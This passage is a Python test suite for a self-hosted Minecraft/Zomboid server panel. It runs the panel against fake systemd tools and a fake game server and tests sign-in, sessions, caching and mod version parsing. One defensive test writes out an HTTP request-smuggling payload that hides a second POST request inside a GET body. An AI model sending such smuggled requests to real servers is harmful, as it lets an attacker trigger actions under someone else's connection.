"""Runs the real panel against fake systemctl, journalctl and Minecraft. Touches nothing real."""
import base64
import contextlib
import glob
import hashlib
import hmac
import html
import fcntl
import filecmp
import gzip
import http.client
import http.server
import io
import json
import math
import os
import random
import re
import shutil
import socket
import socketserver
import struct
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import types
import unittest
import unittest.mock
import urllib.parse
import urllib.request
import uuid
import zipfile
import zlib
from urllib.parse import quote, urlencode

from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec, ed25519, padding, rsa, utils
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.dont_write_bytecode = True
sys.path.insert(0, os.path.join(ROOT, "app"))
import compat  # noqa: E402
import crash  # noqa: E402
import doorman  # noqa: E402
import faces  # noqa: E402
import panel  # noqa: E402
import passkey  # noqa: E402
import push  # noqa: E402
import qr  # noqa: E402
import start  # noqa: E402
import trial  # noqa: E402
import updates  # noqa: E402
import zomboid  # noqa: E402

FAKE_SYSTEMCTL = """#!/bin/bash
echo "$*" >> "$FAKE/calls"
[ -x "$FAKE/hook" ] && { "$FAKE/hook" "$@" || exit 1; }
case "$1" in
  show)
    for unit in "${@:2}"; do
      [ -f "$FAKE/show-$unit" ] && { cat "$FAKE/show-$unit"; echo; continue; }
      case "$unit" in
        -p) break;;
        minecraft.service) printf 'Id=%s\\nActiveState=%s\\nMainPID=0\\nActiveEnterTimestampMonotonic=%s\\nNRestarts=%s\\nInvocationID=%s\\n\\n' $unit "$(cat "$FAKE/active")" "$(cat "$FAKE/since")" "$(cat "$FAKE/restarts" 2>/dev/null)" "$(cat "$FAKE/run" 2>/dev/null)";;
        *@\\**) [ -s "$FAKE/restoring" ] && printf 'Id=%s\\nActiveState=activating\\n\\n' "$(cat "$FAKE/restoring")";;
        *) printf 'Id=%s\\nActiveState=%s\\n\\n' "$unit" "$(cat "$FAKE/backup")";;
      esac
    done;;
esac
exit 0
"""
FAKE_JOURNALCTL = """#!/bin/bash
echo "journalctl $*" >> "$FAKE/calls"
case "$*" in
  *"--grep : Failed with result"*) cat "$FAKE/failed-run" 2>/dev/null;;
  *"-n 1500 --since=-1h"*) cat "$FAKE/last-run" 2>/dev/null;;
  *"This crash report"*) cat "$FAKE/crash" 2>/dev/null;;
  *"^Stopping "*) cat "$FAKE/stopping" 2>/dev/null;;
  *"keep up"*) cat "$FAKE/behind" 2>/dev/null;;
  *--grep*) tac "$FAKE/chat" 2>/dev/null;;  # newest first, like the real one
  *--since=*) cat "$FAKE/joined" 2>/dev/null; rm -f "$FAKE/joined";;
  *"-t mc-offsite"*) cat "$FAKE/copies" 2>/dev/null;;
  *"-t pz-offsite"*) ;;
  *"-t backup-copies"*) cat "$FAKE/copies-said" 2>/dev/null;;
  *"-t mc-backup"*) cat "$FAKE/lastbackup";;
  *--after-cursor=gone*) exit 1;;
  *--after-cursor*) ;;
  *) cat "$FAKE/journal";;
esac
"""


def named_twice(script):
    """Names that a script declares twice in one block. A browser then refuses the whole file, and the page never opens."""
    # Comments, texts and patterns go first. A slash starts a pattern only where a value can start.
    plain = re.sub(r"""(//[^\n]*|/\*.*?\*/)|('(?:\\.|[^'\\\n])*'|"(?:\\.|[^"\\\n])*"|`(?:\\.|[^`\\])*`)|((?<=[(,=:\[!&|?{};])\s*)/(?:\\.|\[(?:\\.|[^\]\\\n])*\]|[^/\\\[\n])+/\w*""",
                   lambda m: "" if m[1] else '""' if m[2] else (m[3] or "") + '""', script, flags=re.S)
    tokens = re.findall(r"[\w$]+|\S", plain)
    blocks, twice, before = [{}], [], {"(": ")", "[": "]", "{": "}"}

    def add(name, kind):
        if name in blocks[-1] and not kind == blocks[-1][name] == "function" or name in blocks[-1] and len(blocks) == 1:
            twice.append(name)
        blocks[-1][name] = kind
    for i, token in enumerate(tokens):
        if token in before:
            blocks.append({})
            if token == "{" and i > 1 and tokens[i - 1] in (")", ">"):  # a function can't name its own inputs again either
                end = i - 1 if tokens[i - 1] == ")" else i - 3
                start, depth = end, 0
                while tokens[end] == ")":
                    depth += (tokens[start] == ")") - (tokens[start] == "(")
                    if depth == 0:
                        break
                    start -= 1
                if tokens[i - 1] == ">" or "function" in tokens[max(0, start - 2):start]:
                    inputs = tokens[start + 1:end] if tokens[end] == ")" else [tokens[end]]
                    blocks[-1].update({name: "input" for name, after in zip(inputs, [*inputs[1:], ","]) if re.match(r"[A-Za-z_$]", name) and after == ","})
        elif token in before.values():
            blocks.pop()
        elif token in ("function", "class") and re.match(r"[A-Za-z_$]", tokens[i + 1]) and tokens[i - 1] in (";", "{", "}", "async", '"'):
            add(tokens[i + 1], token)
        elif token in ("let", "const"):
            depth, wants, at = 0, True, i + 1
            while at < len(tokens):
                now = tokens[at]
                if depth == 0 and (now in (";", "of", "in", ")", "}")):
                    break
                if wants and now in "{[":  # the names inside { a, b: c } or [a, b]
                    end = at + 1 + tokens[at + 1:].index(before[now])
                    for j in range(at + 1, end):
                        if re.match(r"[A-Za-z_$]", tokens[j]) and tokens[j + 1] in (",", "=", before[now]) and tokens[j - 1] != "=":
                            add(tokens[j], "let")
                    at, wants = end + 1, False
                    continue
                if wants:
                    add(now, "let")
                wants = depth == 0 and now == ","
                depth += (now in before) - (now in before.values())
                at += 1
    assert len(blocks) == 1, "the brackets don't match"
    return twice


def add_clients(d):
    """The copy scripts, where install.sh puts them for the panel to hand out."""
    os.makedirs(f"{d}/clients", exist_ok=True)
    for name in ("windows/set-up-copies.cmd", "windows/copy-backups.ps1", "mac-linux/classypanel-copies.sh"):
        shutil.copy(f"{ROOT}/{name}", f"{d}/clients/")


def free_port(tries=random.SystemRandom()):
    """A port for a program that starts in a moment. Not one of those Linux hands out by itself: until the program has it, any
    connection on this computer could get the same one, and now and then a test failed over that."""
    with open("/proc/sys/net/ipv4/ip_local_port_range") as f:
        first = int(f.read().split()[0])
    while True:
        port = tries.randrange(first // 2, first) if first > 4096 else 0
        with socket.socket() as s:
            try:
                s.bind(("127.0.0.1", port))
                return s.getsockname()[1]
            except OSError:
                pass  # something has it already


class FakeGame:
    """Speaks just enough of the Minecraft status and RCON protocols."""

    def __init__(self):
        self.then = None  # what else a command does
        self.rules = {"keep_inventory": "false", "pvp": "true", "random_tick_speed": "3"}
        self.commands, self.online, self.silent = [], 1, 0  # silent: how many questions to ignore
        self.status = self.listen(self.on_status)
        self.rcon = self.listen(self.on_rcon)

    def listen(self, handler):
        sock = socket.create_server(("127.0.0.1", 0))

        def loop():
            while True:
                conn, _ = sock.accept()
                with conn:
                    try:
                        handler(conn)
                    except (OSError, struct.error):
                        pass
        threading.Thread(target=loop, daemon=True).start()
        return sock.getsockname()[1]

    def on_status(self, conn):
        if self.silent:
            self.silent -= 1
            return
        for _ in range(2):
            panel.recv_exact(conn, panel.read_varint(conn))
        text = json.dumps({"version": {"name": "Paper 26.4.1"}, "players": {"online": self.online, "max": 20, "sample": [{"name": "classy117"}][:self.online]}}).encode()
        body = b"\0" + panel.varint(len(text)) + text
        conn.sendall(panel.varint(len(body)) + body)

    def on_rcon(self, conn):
        while True:
            size, = struct.unpack("<i", panel.recv_exact(conn, 4))
            body = panel.recv_exact(conn, size)
            ident, kind = struct.unpack("<ii", body[:8])
            text = body[8:-2].decode()

            def send(i, k, reply):
                data = struct.pack("<ii", i, k) + reply + b"\0\0"
                conn.sendall(struct.pack("<i", len(data)) + data)
            if kind == 3:
                send(ident if text == "rcon-secret" else -1, 2, b"")
            else:
                self.commands.append(text)
                if self.then:
                    self.then(text)
                if text.startswith("tellraw"):
                    send(ident, 0, b"" if self.online else b"No player was found")
                elif text.startswith("gamerule "):
                    _, rule, *value = text.split()
                    if rule not in self.rules:
                        send(ident, 0, b"Incorrect argument for command")
                    elif value and value[0] == self.rules[rule]:
                        send(ident, 0, f"Game rule {rule} is already set to {value[0]}".encode())
                    else:
                        self.rules[rule] = value[0] if value else self.rules[rule]
                        send(ident, 0, f"Game rule {rule} is {'now' if value else 'currently'} set to {self.rules[rule]}".encode())
                elif text == "players":  # Project Zomboid
                    send(ident, 0, ("Players connected (%d): \n" % self.online + "-classy117\n" * self.online).encode())
                elif text == "list" and not self.online:  # Minecraft
                    send(ident, 0, b"There are 0 of a max of 20 players online: ")
                elif text.startswith("servermsg "):
                    send(ident, 0, b"Message sent.")
                elif text == "long":
                    send(ident, 0, b"x" * 4096)
                    send(ident, 0, b"y" * 10)
                elif text == "banlist":
                    send(ident, 0, b"joe 203.0.113.9 banned\n* Password=our secret")
                else:
                    send(ident, 0, "\u00a7aThere are 1 players".encode())


LAUNCHER = "fabric-server-mc.26.4-loader.0.20.1-launcher.1.1.2.jar"
# Says it's up, unless the mods folder has "bad" in it. Notes what it was asked to run.
FAKE_JAVA = """#!/bin/bash
case "$*" in *--install-server*) version=${3#neoforge-}; into=libraries/net/neoforged/neoforge/${version%-installer.jar}
  mkdir -p "$into" && echo args > "$into/unix_args.txt"; exit;;
  *--installServer*) version=${3#forge-}; version=${version%-installer.jar}; into=libraries/net/minecraftforge/forge/$version
  case $version in 1.16*) echo f > "forge-$version.jar"; echo m > minecraft_server.1.16.5.jar;; *) mkdir -p "$into" && echo args > "$into/unix_args.txt";; esac; exit;; *--help*) exit;; *paperclip.patchonly*) echo "$*" >> "$(dirname "$0")/patched"; mkdir -p cache; echo m > cache/mojang.jar; exit;; esac
echo "$* in $PWD with $(ls mods plugins 2>/dev/null | grep jar | tr '\\n' ' ')" >> "$(dirname "$0")/ran"
if ls plugins 2>/dev/null | grep -q broken; then
  echo "[12:00:00 ERROR]: Could not load 'plugins/broken.jar' in folder 'plugins'"
  echo "org.bukkit.plugin.UnknownDependencyException: Unknown/missing dependency plugins: [Vault]. Please download and install these plugins to run 'Broken'."
fi
if ls mods 2>/dev/null | grep -q bad; then
  echo "[12:00:00] [main/ERROR]: Incompatible mods found!"; printf '\\t - Mod Bad needs Good\\n'; exit 1
fi
if ls myworld/datapacks 2>/dev/null | grep -q "^stops"; then cat "$(dirname "$0")/stops.log"; exit 0; fi
if ls myworld/datapacks 2>/dev/null | grep -q "^hurt"; then cat "$(dirname "$0")/hurt.log"; fi
echo '[12:00:01] [Server thread/INFO]: Done (0.1s)! For help, type "help"'
trap 'exit 143' TERM
while :; do sleep 0.05; done
"""


def plugin(name, version="1.0", api="1.21"):
    """A Paper plugin, as small as Paper takes it."""
    return zipped(plugin__yml=f"name: {name}\nversion: '{version}'\nmain: com.example.{name}\napi-version: '{api}'\n# a comment: here\n")


def paperclip(version):
    """Paper's file, as far as the panel looks into it."""
    return zipped(**{"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\nMain-Class: io.papermc.paperclip.Main\n", "META-INF/versions.list": f"abc\t{version}\t{version}/server-{version}.jar\n"})


NEO_VERSIONS = ("21.4.1", "26.3.0.9", "26.3.0.10", "26.4.0.7-beta", "26.4.0.12-beta", "26.4.1.2-beta", "26.5.0.0-alpha.1+snapshot-1")


def neoforge_installer(version, game):
    return zipped(install_profile__json=json.dumps({"version": f"neoforge-{version}", "minecraft": game}))


def forge_installer(version):
    # the ones for 1.17 and newer don't have the path that older ones do
    says = {"profile": "forge", "version": version.replace("-", "-forge-", 1)} if int(version.split(".")[1]) > 16 or version[:2] != "1." else {"path": f"net.minecraftforge:forge:{version}"}
    return zipped(**{"install_profile.json": json.dumps(says), "net/minecraftforge/installer/SimpleInstaller.class": "x"})


def forge_mod(ident, version, needs=(("forge", "[47,)"),)):
    text = f'modLoader="javafml"\n[[mods]]\nmodId="{ident}"\nversion="{version}"\ndisplayName="{ident.title()}"\n' + "".join(
        f'[[dependencies.{ident}]]\nmodId="{need}"\nmandatory=true\nversionRange="{wanted}"\nside="BOTH"\n' for need, wanted in needs)
    return zipped(**{"META-INF/mods.toml": text})


def neoforge_mod(ident, version, needs=(), **more):
    text = f'modLoader="javafml"\n[[mods]]\nmodId="{ident}"\nversion="{version}"\ndisplayName="{ident.title()}"\n' + "".join(
        f'[[dependencies.{ident}]]\nmodId="{need}"\ntype="{kind}"\nversionRange="{wanted}"\nside="{side}"\n' for need, kind, wanted, side in needs)
    return zipped(**{"META-INF/neoforge.mods.toml": text, **more})


def zipped(**files):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        for name, text in files.items():
            z.writestr(zipfile.ZipInfo(name.replace("__", "."), (2026, 1, 1, 0, 0, 0)), text)  # the same bytes whenever it's made
    return out.getvalue()


class PanelTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        d = self.dir = self.tmp.name
        self.game = FakeGame()
        self.port = free_port()
        now_us = int(time.clock_gettime(time.CLOCK_MONOTONIC) * 1e6)
        line = {"__CURSOR": "s=1;i=1", "__REALTIME_TIMESTAMP": "1797616895093177"}
        noise = "[12:01:35] [RCON Client /127.0.0.1 #8/INFO]: Thread RCON Client /127.0.0.1 shutting down"
        self.put("active", "active")
        self.put("since", str(now_us - 3_700_000_000))
        self.put("backup", "inactive")
        self.put("restoring", "")
        self.put("lastbackup", "OK: fine")
        self.put("calls", "")
        self.put("journal", "\n".join(json.dumps({**line, "MESSAGE": m}) for m in (
            "[09:32:17] [Server thread/INFO]: System chat: classy117 joined the game",
            noise, "[09:32:18] [Server thread/WARN]: <b>slow</b>", list("caf\u00e9".encode("latin-1")))))
        self.put("list", "server-2026-12-18-09-26.tar.gz 100\nserver-2026-12-18-12-00.tar.gz 200\nevil 5\n")
        self.put("minecraft-rcon", "rcon-secret\n")
        for name, text in (("systemctl", FAKE_SYSTEMCTL), ("journalctl", FAKE_JOURNALCTL)):
            self.put(name, text)
            os.chmod(os.path.join(d, name), 0o755)
        with open(os.path.join(ROOT, "deploy", "servers.json")) as f:
            config = json.load(f)
        config["port"] = self.port
        # the names on homebase, which the tests below expect
        config.update(name="homebase", hosts=["panel.example.net"])
        config["servers"][0].update(name="oakcraft", copy_to="deskpc")
        config["servers"].append({"id": "zomboid", "tab": "zomboid", "name": "knoxtown", "unit": None})
        config["servers"][0].update(countdown=[0.02, 0.01], poll_seconds=0.05, empty_poll=0.05, empty_seconds=0.3, log_seconds=0,
                                    download_socket=os.path.join(d, "download.sock"))  # not the one this computer may have
        config["servers"][0].update(game_port=self.game.status, rcon_port=self.game.rcon,
                                    backup_list=os.path.join(d, "list"))
        self.settings(config)
        self.put("config", json.dumps(config))
        salt = b"0" * 16
        self.put("password", f"{salt.hex()} {panel.hash_password('correct horse', salt).hex()}")
        self.env = {"CLASSYPANEL_UNIT_DIR": os.path.join(d, "units"), **self.more_env, "PATH": d + ":/usr/bin:/bin", "FAKE": d, "STATE_DIRECTORY": d, "RUNTIME_DIRECTORY": d, "CLASSYPANEL_CONFIG": os.path.join(d, "config"),
               "CLASSYPANEL_PASSWORD": os.path.join(d, "password"), "CREDENTIALS_DIRECTORY": d,
               "CLASSYPANEL_COPY_KEYS": os.path.join(d, "copy-keys"), "CLASSYPANEL_CLIENTS": os.path.join(d, "clients"),
               "CLASSYPANEL_DOOR": os.path.join(d, "door.json")}
        self.launch()
        self.addCleanup(self.stop)
        self.cookie = ""

    more_env = {}

    def settings(self, config):
        pass

    def launch(self):
        self.process = subprocess.Popen([sys.executable, "-I", os.path.join(ROOT, "app", "panel.py")],
                                        env=self.env, stderr=subprocess.PIPE, text=True)
        said = self.process.stderr.readline()
        if "classypanel is on" not in said:
            try:
                rest = self.process.communicate(timeout=10)[1]  # it is stopping by itself, and still saying why
            except subprocess.TimeoutExpired:
                self.process.kill()
                rest = self.process.communicate()[1]
            self.fail("the panel didn't start: " + said + rest)

    def stop(self):
        self.process.terminate()
        self.process.communicate()

    def put(self, name, text):
        with open(os.path.join(self.dir, name), "w") as f:
            f.write(text)

    def calls(self):
        with open(os.path.join(self.dir, "calls")) as f:
            return [c for c in f.read().splitlines() if "--no-block" in c]

    def ask(self, path, body=None, headers=None, method=None):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        send = {"Cookie": self.cookie}
        if body is not None:
            send["X-Classypanel"] = "1"
        send.update(headers or {})
        conn.request(method or ("GET" if body is None else "POST"), path,
                     None if body is None else json.dumps(body), send)
        r = conn.getresponse()
        data = r.read()
        conn.close()
        self.headers = r.headers
        return r.status, json.loads(data) if r.headers["Content-Type"] == "application/json" else data

    def sign_in(self):
        status, _ = self.ask("/api/login", {"password": "correct horse"})
        self.assertEqual(status, 200)
        self.assertIn("HttpOnly; SameSite=Strict", self.headers["Set-Cookie"])
        self.cookie = self.headers["Set-Cookie"].split(";")[0]

    def test_everything_needs_a_sign_in(self):
        self.assertEqual(self.ask("/api/state")[0], 401)
        for action in ("start", "stop", "restart", "backup", "restore", "delete", "command", "cancel", "player"):
            self.assertEqual(self.ask(f"/api/minecraft/{action}", {})[0], 401)
        self.assertEqual(self.ask("/api/minecraft/skin?player=" + "a" * 32)[0], 401)
        self.assertEqual(self.calls(), [])
        self.sign_in()
        self.assertEqual(self.ask("/api/state")[0], 200)
        self.ask("/api/logout", {})
        self.assertEqual(self.ask("/api/state")[0], 401)

    def test_what_comes_with_a_question_is_never_a_second_one(self):
        """Tailscale and Cloudflare send several people's requests over one connection. What one of them puts behind a GET can't become the start of another's."""
        self.sign_in()
        hidden = f"POST /api/minecraft/stop HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\nX-Classypanel: 1\r\nContent-Length: 0\r\nX-Rest: ".encode()
        for verb, length in (("GET", f"Content-Length: {len(hidden)}"), ("HEAD", f"Content-Length: {len(hidden)}"), ("GET", "Transfer-Encoding: chunked")):
            with socket.create_connection(("127.0.0.1", self.port), timeout=5) as conn:
                body = hidden if "Content" in length else b"%x\r\n%s\r\n0\r\n\r\n" % (len(hidden), hidden)
                conn.sendall(f"{verb} /api/setup HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\n{length}\r\n\r\n".encode() + body)
                answer = b""
                with contextlib.suppress(ConnectionResetError):
                    conn.sendall(f"GET / HTTP/1.1\r\nHost: 127.0.0.1:{self.port}\r\nCookie: {self.cookie}\r\n\r\n".encode())
                    while data := conn.recv(65536):
                        answer += data
            self.assertEqual(answer.count(b"HTTP/1.1 "), 1, answer[:2000])
            self.assertIn(b"Connection: close", answer)
        self.assertEqual(self.calls(), [])

    def test_sign_in_survives_a_restart_but_not_a_new_password(self):
        self.sign_in()
        self.stop()
        self.launch()
        self.assertEqual(self.ask("/api/state")[0], 200)
        path = os.path.join(self.dir, "sessions.json")
        self.assertEqual(os.stat(path).st_mode & 0o777, 0o600)
        with open(path) as f:
            self.assertNotIn(self.cookie.split("=")[1], f.read())
        salt = b"1" * 16
        self.put("password", f"{salt.hex()} {panel.hash_password('another one', salt).hex()}")
        self.assertEqual(self.ask("/api/state")[0], 401)

    def test_expired_sign_in(self):
        self.sign_in()
        self.stop()
        with open(os.path.join(self.dir, "sessions.json")) as f:
            saved = json.load(f)
        self.put("sessions.json", json.dumps({k: time.time() - 1 for k in saved}))
        self.launch()
        self.assertEqual(self.ask("/api/state")[0], 401)

    def test_signed_in_as_long_as_it_is_used(self):
        self.sign_in()
        self.ask("/api/state")
        self.assertIsNone(self.headers["Set-Cookie"])  # it's still new
        path = os.path.join(self.dir, "sessions.json")
        self.stop()
        with open(path) as f:
            saved = json.load(f)
        self.put("sessions.json", json.dumps({k: time.time() + 3 * 86400 for k in saved}))
        self.launch()
        self.ask("/api/state")
        self.assertIn(self.cookie + ";", self.headers["Set-Cookie"])
        self.assertIn("Max-Age=2592000; HttpOnly", self.headers["Set-Cookie"])
        with open(path) as f:
            self.assertGreater(min(v[0] for v in json.load(f).values()), time.time() + 29 * 86400)  # the old way of saving them still works
        self.assertEqual(os.stat(path).st_mode & 0o777, 0o600)

    def test_problems_from_before(self):
        self.sign_in()
        line = {"__CURSOR": "s=1;i=1", "_SYSTEMD_UNIT": "minecraft.service"}
        old = [("100", "[09:00:00] [Server thread/WARN]: slow"), ("200", "[09:00:00] [Server thread/INFO]: fine"), ("300", "[09:00:00] [Server thread/ERROR]: broken"), ("1797616895099999", "[09:00:00] [Server thread/ERROR]: in the log already")]
        self.put("chat", "".join(json.dumps({**line, "__REALTIME_TIMESTAMP": t, "MESSAGE": m}) + "\n" for t, m in old))
        self.assertEqual([x["text"] for x in self.ask("/api/state")[1]["problems"]], ["slow", "broken"])
        self.assertEqual(self.ask("/api/state?cursor=s=1;i=1")[1]["problems"], [])

    def test_what_belongs_to_an_error(self):
        self.sign_in()
        texts = ["\tat a.b.C(D.java:1)", "[09:00:00] [Server thread/INFO]: hi", "Starting net.fabricmc", "[09:00:00] [Server thread/WARN]: oops", "java.lang.IllegalStateException: no", "\tat a.b.C(D.java:1)", "Caused by: x", "[09:00:00] [Server thread/INFO]:  at home"]
        self.put("journal", "\n".join(json.dumps({"__CURSOR": "s=1;i=1", "__REALTIME_TIMESTAMP": "1", "MESSAGE": m}) for m in texts))
        self.assertEqual([x["level"] for x in self.ask("/api/state")[1]["log"]["lines"]], ["ERROR", "INFO", "INFO", "WARN", "WARN", "WARN", "WARN", "INFO"])

    def test_the_last_day(self):
        self.assertEqual(self.ask("/api/minecraft/history")[0], 401)
        self.sign_in()
        self.assertEqual(self.ask("/api/minecraft/history"), (200, {"points": [], "every": 300}))
        self.stop()
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        self.put("config", json.dumps({**config, "watch_seconds": 0.05, "history_seconds": 0.3}))
        self.put("history.json", json.dumps({"minecraft": [[int(time.time()) - 90000, 1, 2], [int(time.time()) - 80000, 3, 4]]}))
        self.launch()
        points = []
        for _ in range(100):
            points = self.ask("/api/minecraft/history")[1]["points"]
            if len(points) > 2:
                break
            time.sleep(0.05)
        self.assertEqual((points[0][1:], points[-1][1:]), ([3, 4], [None, 1, None, None]))  # yesterday's is gone. the pretend server has no memory
        self.put("active", "inactive")
        time.sleep(0.8)
        self.assertEqual(self.ask("/api/minecraft/history")[1]["points"][-1][1:], [None, None, None, None])

    def test_the_graph_keeps_the_most_memory(self):
        used, own = iter([5, 9, 6, 4]), iter([2, 3, 1, 4])
        fake = types.SimpleNamespace(meters={}, paces={}, peaks={}, tops={}, loads={}, history={}, recent={}, owns={}, shortages={}, own_memory=lambda server, pid: {"used": next(own), "most": 10}, config={"history_seconds": 300},
                                     status=lambda server, info: {"uptime": 10, "players": {"online": 1}})
        with unittest.mock.patch.multiple(panel, unit_info=lambda unit: {"MainPID": "0"}, process_memory=lambda pid: (next(used), None), save_state=lambda *_: None):
            for now in (1000, 1100, 1200, 1300):  # a short jump between two points counts too
                with unittest.mock.patch.object(panel.time, "time", return_value=now):
                    panel.Panel.sample(fake, {"id": "minecraft", "unit": "x", "game": "minecraft"})
        self.assertEqual([(point[1], point[4]) for point in fake.history["minecraft"]], [(5, 2), (9, 4)])

    def test_the_graph_keeps_the_most_load(self):
        loads = iter([.2, .3, .61234, .4])
        fake = types.SimpleNamespace(meters={"minecraft": types.SimpleNamespace(measure=lambda pid: next(loads))}, paces={}, peaks={}, tops={}, loads={}, history={}, recent={}, owns={}, shortages={}, own_memory=None,
                                     config={"history_seconds": 250}, status=lambda server, info: {"uptime": 100, "players": None})
        with unittest.mock.patch.multiple(panel, unit_info=lambda unit: {"MainPID": "0"}, process_memory=lambda pid: (None, None), save_state=lambda *_: None):
            for now in (1000, 1100, 1200, 1300):
                with unittest.mock.patch.object(panel.time, "time", return_value=now):
                    panel.Panel.sample(fake, {"id": "minecraft", "unit": "x", "game": "minecraft"})
        self.assertEqual([point[1:] for point in fake.history["minecraft"]], [[None, None, .2, None], [None, None, .612, None]])

    def test_the_version_of_the_game(self):
        self.sign_in()
        state = self.ask("/api/state")[1]
        self.assertEqual(state["game_version"], "26.4.1")
        self.assertNotIn("version", state["players"])
        self.game.online = 0
        self.put("active", "inactive")
        self.assertEqual(self.ask("/api/state")[1]["game_version"], "26.4.1")  # it's still known while the server is off

    def test_how_busy_the_game_is(self):
        spin = subprocess.Popen([sys.executable, "-c", "open('/proc/self/comm', 'w').write('Server thread')\nwhile True: pass"])
        self.addCleanup(spin.wait)
        self.addCleanup(spin.kill)
        time.sleep(0.3)
        pace = panel.Pace()
        self.assertIsNone(pace.measure(str(spin.pid)))
        time.sleep(0.4)
        self.assertGreater(pace.measure(str(spin.pid)), 0.4)
        self.assertIsNone(pace.measure(str(os.getpid())))  # another run of the server
        self.assertIsNone(pace.measure("0"))
        # Zomboid runs under a script, and it's the first thread there that does the work.
        script = subprocess.Popen(["bash", "-c", f"{sys.executable} -c 'x = b\"x\" * 60_000_000\nwhile True: pass' & echo $!; wait"], stdout=subprocess.PIPE, text=True)
        game = int(script.stdout.readline())
        self.addCleanup(script.communicate)
        self.addCleanup(os.kill, game, 9)
        time.sleep(0.5)
        self.assertEqual(panel.game_process(str(script.pid)), str(game))
        self.assertGreater(panel.process_memory(str(script.pid))[0], 50_000_000)
        pace = panel.Pace(None)
        self.assertIsNone(pace.measure(str(script.pid)))
        time.sleep(0.4)
        self.assertGreater(pace.measure(str(script.pid)), 0.4)
        self.assertIsNone(pace.measure("0"))
        for load, behind, word in ((None, False, None), (0.1, False, "smooth"), (0.8, False, "busy"), (0.97, False, "slow"), (0.1, True, "slow")):
            self.assertEqual(panel.pace_word(load, behind), word)

    def test_the_page_calls_this_computer_by_its_name(self):
        page = self.ask("/")[1].decode()
        self.assertNotIn("@NAME@", page)
        self.assertIn('<img src="/mark.svg?v=', page)
        self.assertEqual(page.count(">homebase<") + page.count('value="homebase"'), 6)
        # with no name in servers.json, it is the computer's own name
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        self.put("config", json.dumps({**config, "name": ""}))
        self.stop()
        self.launch()
        own = html.escape(socket.gethostname().split(".")[0])
        self.assertEqual(self.ask("/")[1].decode().count(f">{own}<"), 4)

    def test_page_kept_on_the_device(self):
        self.sign_in()
        page = self.ask("/")[1].decode()
        tag = re.search(r'<html lang="en" data-build="(\w+)">', page)[1]
        self.assertTrue(self.ask("/api/state")[1]["build"].endswith("-" + tag))  # or the page would think it's an old one
        worker = self.ask("/sw.js")[1].decode()
        self.assertEqual(self.headers["Cache-Control"], "private, no-cache")
        kept = re.search(r"matchAll\(/(.+?)/g\)", worker)[1].replace("\\/", "/")
        files = {f.split("?")[0] for f in re.findall(kept, page)}
        self.assertLessEqual({"/app.js", "/style.css", "/mark.svg", "/inter.woff2", "/inter-tight.woff2", "/names.js"}, files)
        self.assertFalse([f for f in files if f.startswith("/icon-start")])
        styles = self.ask("/style.css")[1].decode()
        for height in re.findall(r"\(device-height: (\d+)px\)", page):  # the loading logo is where each launch picture has it
            self.assertIn(f"(device-height:{height}px){{.boot{{height:{height}px}}}}", styles)
        self.assertIn('id="boot"', page)
        self.assertIn('href="/?signin">try again', page)  # for when the script can't start. "/" may come from the device

    def test_public_address_needs_the_cloudflare_login(self):
        public = {"Host": "panel.example.net"}
        passed = {**public, "Cf-Access-Jwt-Assertion": "x", "X-Forwarded-Proto": "https"}
        self.assertEqual(self.ask("/", headers=public)[0], 403)
        self.assertEqual(self.ask("/api/login", {"password": "correct horse"}, public)[0], 403)
        self.assertEqual(self.ask("/icon-180.png", headers=public)[0], 200)
        self.assertEqual(self.ask("/", headers=passed)[0], 200)
        self.assertEqual(self.ask("/api/state", headers=passed)[0], 401)  # the password still applies
        self.assertEqual(self.ask("/api/login", {"password": "correct horse"}, passed)[0], 200)
        self.assertTrue(self.headers["Set-Cookie"].endswith("; Secure"))

    def test_opens_fast_and_dark(self):
        page = self.ask("/")[1].decode()
        policy = self.headers["Content-Security-Policy"]
        style = re.search("<style>(.*?)</style>", page)[1]
        self.assertIn("'sha256-" + base64.b64encode(hashlib.sha256(style.encode()).digest()).decode() + "'", policy)
        self.assertNotIn("https://", page.split("</head>")[0])  # nothing to wait for from other sites
        css = re.search(r'"(/style.css\?v=\w+)"', page)[1]
        styles = self.ask(css)[1].decode()
        fonts = re.findall(r"url\((/[^)]+)\)", styles)
        self.assertEqual(len(fonts), 3)
        for path in [css, *fonts, *re.findall(r'(?:href|src)="(/[^"]+\?v=\w+)"', page)]:
            self.assertEqual(self.ask(path)[0], 200)
            self.assertIn("immutable", self.headers["Cache-Control"], path)
        for path in re.findall(r'rel="preload" as="font"[^>]*href="([^"]+)"', page):
            self.assertIn(path, fonts)  # or it would be downloaded twice
        for path in ("/", "/app.js", "/app.js?v=old"):
            self.assertEqual(self.ask(path)[0], 200)
            self.assertIn("no-cache", self.headers["Cache-Control"], path)
        shown = re.findall(r'startup-image" media="\(device-width: (\d+)px\) and \(device-height: (\d+)px\) and '
                           r'\(-webkit-device-pixel-ratio: (\d)\)[^"]*" href="([^"]+)"', page)
        self.assertEqual(len(shown), 11)
        for w, h, r, path in shown:
            image = self.ask(path)[1]
            self.assertEqual(struct.unpack(">II", image[16:24]), (int(w) * int(r), int(h) * int(r)))

    def test_which_minecraft_a_mod_is_for(self):
        for wanted, version, file, game in (
                (["~26.4"], "0.27.0+mc26.4", "lithium.jar", "26.4"), (["~26.4-"], "0.169.3+26.4", "fabric-api.jar", "26.4"), ([">=26.4 <26.5-"], "1.26.11.1", "a-26.4-1.26.11.1.jar", "26.4"),
                ([">=26.3-rc.1"], "0.3.0-alpha.0.10+26.4", "x.jar", "26.4"), ([">=26.3-rc.1"], "0.3.0", "x-mc26.4-0.3.0.jar", "26.4"), ([">=26.3-rc.1"], "27.1", "x-27.1.jar", "26.3"),
                (["26.3", "26.4.1"], "1+9.9", "x.jar", "26.4.1"), ([">= 26.4"], "1", "x.jar", "26.4"), (["26.4.x"], "1", "x.jar", "26.4"), ([">1.21.4"], "1", "x.jar", "1.21.4"),
